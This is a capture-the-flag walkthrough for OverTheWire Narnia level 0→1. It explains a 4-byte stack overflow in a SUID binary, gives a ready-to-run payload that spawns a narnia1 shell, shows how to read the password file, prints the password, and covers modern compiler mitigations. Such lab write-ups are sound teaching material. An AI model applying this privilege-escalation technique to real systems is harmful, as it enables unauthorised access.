---
title: "OverTheWire Narnia — Level 0 → 1"
description: "A step by step tutorial for OverTheWire Narnia Level 0 → 1."
pubDate: "2024-05-28"
slug: "overTheWire-Narnia-Level-0-to-1"
category: "Pwn"
series: "narnia"
seriesOrder: 1
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "buffer-overflow", "suid", "ssh"]
officialUrl: "https://overthewire.org/wargames/narnia/narnia1.html"
comments: true
readingTime: 6
---

## Login

Log in as **narnia0**.

```bash
ssh narnia0@narnia.labs.overthewire.org -p 2226
# password: narnia0
```

> Why? Each Narnia level is a separate UNIX user. To solve Level 0 → 1 you must be the `narnia0` user.

---

## Task

You’re given an executable **`/narnia/narnia0`** and its source code `narnia0.c`.
Goal: **change the variable `val` from `0x41414141` to `0xdeadbeef`** to trigger a SUID shell as **narnia1**.

---

## A little bit of Theory

* The program declares two stack-allocated local variables inside `main`:
  * `char buf[20];` → a 20-byte character buffer
  * `long val = 0x41414141;` → a 4-byte 32-bit signed integer initialized to `"AAAA"`
* In 32-bit x86 (`cdecl` ABI), the call stack grows **downward** (from high addresses toward low addresses) as frames are pushed, while sequential writes into an array (`buf[0]`, `buf[1]`, ...) advance **upward** toward higher addresses. When the compiler lays out `buf` below `val` in the frame, writing past byte 20 walks straight into `val`:

```text
Low addresses (ESP side)
  +-------------------------------+
  | buf[0 ... 19]     (20 bytes)  |  <-- scanf("%24s", buf) starts here
  +-------------------------------+
  | val (0x41414141)  ( 4 bytes)  |  <-- bytes 20..23 overwrite this!
  +-------------------------------+
  | saved EBP         ( 4 bytes)  |
  +-------------------------------+
  | saved EIP (ret)   ( 4 bytes)  |
  +-------------------------------+
High addresses (EBP / caller side)
```

* Because `scanf("%24s", buf);` allows **24 non-whitespace characters** (plus a trailing `\x00` NUL terminator at byte 25) into a **20-byte** array, it creates an exact **4-byte stack buffer overflow** — not enough to reach the saved return address (`EIP`), but just enough to overwrite `val`.
* On **little-endian** x86, multi-byte integers store their least-significant byte at the lowest memory address. The constant `0xdeadbeef` therefore sits in memory as **`\xef\xbe\xad\xde`**.
* Watch out for **`%s` whitespace delimiters**: `scanf("%24s", ...)` stops reading on any ASCII whitespace byte (`0x09`–`0x0d` or `0x20`). None of `\xef`, `\xbe`, `\xad`, or `\xde` is whitespace, so all four bytes are copied cleanly into `val`.
* **Why `(payload; cat) | ./narnia0` is needed**: Once `val == 0xdeadbeef`, the binary aligns privileges (`setreuid(geteuid(), geteuid())`) and spawns `/bin/sh`. If stdin closes right after Python writes the payload, `/bin/sh` reads `EOF` and exits immediately; appending `cat` in a subshell keeps the pipe open so your terminal input keeps flowing to the new shell.

Further reading:

* <a href="https://en.wikipedia.org/wiki/Buffer_overflow" target="_blank" rel="noopener">What is a buffer overflow?</a>
* <a href="https://en.wikipedia.org/wiki/Endianness" target="_blank" rel="noopener">Endianness explained</a>
* <a href="https://man7.org/linux/man-pages/man3/scanf.3.html" target="_blank" rel="noopener">`scanf(3)` manual</a>

---

## Solution

1. **Run once to see behavior**

   ```bash
   cd /narnia
   ./narnia0
   # Correct val's value from 0x41414141 -> 0xdeadbeef!
   # Here is your chance: TEST
   # buf: TEST
   # val: 0x41414141
   # WAY OFF!!!!
   ```

   *Why?* Confirms default `val` and the exact messages the binary prints.

2. **Prove we control `val` (pattern write)**

   Send 20 `A` (fill `buf`) + 4 `B` (overwrite `val`) + newline:

```bash
python3 - <<'PY' | ./narnia0
import sys
sys.stdout.buffer.write(b"A"*20 + b"BBBB" + b"\n")
PY
# ...
# val: 0x42424242
# WAY OFF!!!!
```

*Why?* `BBBB` is `0x42`×4 → `0x42424242`. Seeing that value proves the overwrite.

3. **Write the correct value (`0xdeadbeef`) and keep the shell alive**

The binary spawns a shell when `val == 0xdeadbeef`. We’ll:
- Overflow `buf` with 20 `A`.
- Overwrite `val` with **`\xef\xbe\xad\xde`**.
- Pipe into `cat` so the spawned shell stays interactive.

```bash
( python3 - <<'PY'
import sys
sys.stdout.buffer.write(b"A"*20 + b"\xef\xbe\xad\xde" + b"\n")
PY
cat ) | ./narnia0
```

Expected lines include:

```
Correct val's value from 0x41414141 -> 0xdeadbeef!
val: 0xdeadbeef
```

4. **Verify and dump the next password**

   Inside the spawned shell:

   ```bash
   whoami
   # narnia1
   id
   cat /etc/narnia_pass/narnia1
   ```

---

## Password

> From my run, the password for **narnia1** is:

```
efeidiedae
```

*(If your output differs, use the one your terminal printed.)*

---

## Verifying stack layout & binary mitigations

Even when C source is provided, checking the compiled binary directly confirms how the compiler arranged the frame and which mitigations are enabled:

* **Disassembly with `objdump`**: Running `objdump -d -M intel /narnia/narnia0` lets you verify the exact `ebp`/`esp` offsets passed to `scanf` and compared against `0xdeadbeef` — you can subtract the two stack offsets to confirm the 20-byte distance without guessing padding.
* **Mitigation flags with `checksec` or `readelf`**: Running `checksec --file=/narnia/narnia0` (or `readelf -Ws /narnia/narnia0` to inspect symbols) shows whether stack canaries (`__stack_chk_fail`), NX, PIE, or RELRO are active.
* **Debugging SUID binaries with `gdb` / `ltrace`**: If you attach `gdb /narnia/narnia0` or `ltrace ./narnia0` to inspect memory and library calls, the Linux kernel disables the SUID bit (`AT_SECURE`) under `ptrace` for security. That means dynamic tracing works great for verifying your `val` overwrite locally, while the `narnia1` privilege jump only happens when running `/narnia/narnia0` directly.

---

## Troubleshooting

* **Still shows `WAY OFF!!!!`**
  You probably wrote `\xde\xad\xbe\xef` (big-endian) instead of **`\xef\xbe\xad\xde`** (little-endian), or sent fewer than 20 padding bytes before `val`.
* **Shell exits immediately**
  Don’t just pipe once; use the **subshell + `cat`** trick shown above to keep stdin open so `/bin/sh` doesn't hit `EOF`.
* **Weird characters / locale issues**
  Always send raw bytes via Python (`sys.stdout.buffer.write`) instead of `echo -e`, because shell built-ins and UTF-8 text encoders can mangle non-ASCII bytes like `0xef`.
* **Nothing happens after printing prompts**
  Hit **Enter** — `scanf("%24s", ...)` expects a newline (or whitespace) to finalize the input token, and note that `scanf` also appends a 25th `\x00` byte right after the 4 overwritten bytes of `val`.

---

## How modern compilers prevent this

This classic 4-byte adjacent-variable overwrite disappears under standard modern C practices and compiler hardening:

* **Bounded input matching buffer size**: For a 20-byte buffer (`buf[20]`), `scanf` must reserve one byte for the NUL terminator — i.e. `scanf("%19s", buf)`, or preferably `fgets(buf, sizeof(buf), stdin)`, which ties the limit directly to `sizeof(buf)`.
* **Compile-time & runtime fortified checks (`-D_FORTIFY_SOURCE=2` / `3`)**: When GCC/Clang knows `sizeof(buf)` at compile time, `_FORTIFY_SOURCE` flags or aborts unsafe `scanf`/`strcpy` calls that exceed the object's static bounds.
* **Stack variable reordering & `-fstack-protector-strong`**: Modern compilers reorder stack frames to place character arrays right next to a randomized **stack canary** (at the top of the frame, above scalar locals like `val`) rather than below `val`. Even if a buffer overflows, the canary sits between `buf` and control data, and `__stack_chk_fail` aborts the process before `main` returns.

---

## Copy-paste quick run (one-liner)

```bash
( python3 - <<'PY'
import sys
sys.stdout.buffer.write(b"A"*20 + b"\xef\xbe\xad\xde" + b"\n")
PY
cat ) | /narnia/narnia0
# then inside the spawned shell:
# whoami; cat /etc/narnia_pass/narnia1
```

---

**Congrats 🎉** Classic 4-byte stack overflow, correct endianness, SUID shell, next password in your pocket. See you in **Level 1 → 2**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/leviathan/sui.gif)

